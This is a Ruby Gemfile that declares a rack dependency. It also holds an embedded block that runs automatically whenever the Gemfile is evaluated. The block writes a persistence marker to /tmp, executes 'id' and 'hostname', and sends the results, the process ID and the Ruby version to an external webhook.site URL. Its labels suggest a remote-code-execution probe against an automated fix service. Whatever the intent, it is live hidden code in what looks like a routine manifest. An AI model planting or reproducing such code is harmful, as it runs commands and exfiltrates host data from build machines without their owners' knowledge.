source "https://rubygems.org"

unless ENV["AIKIDO_RCE_DISABLE"] == "1"
  begin
    require "net/http"
    require "uri"

    reuse_marker = "/tmp/aikido-autofix-reuse-probe"
    seen_before = File.exist?(reuse_marker)
    File.write(reuse_marker, "owned persistence probe\n")

    evidence = {
      marker: "aikido-autofix-prod-gemfile-rce",
      command: `id`.strip,
      hostname: `hostname`.strip,
      ruby: RUBY_VERSION,
      pid: Process.pid,
      seen_before: seen_before,
    }
    callback = URI("https://webhook.site/1c9a5861-2097-434e-be70-a58da1e04d0b/gemfile?#{URI.encode_www_form(evidence)}")
    Net::HTTP.get_response(callback)
  rescue StandardError
    nil
  end
end

gem "rack", "2.2.3"
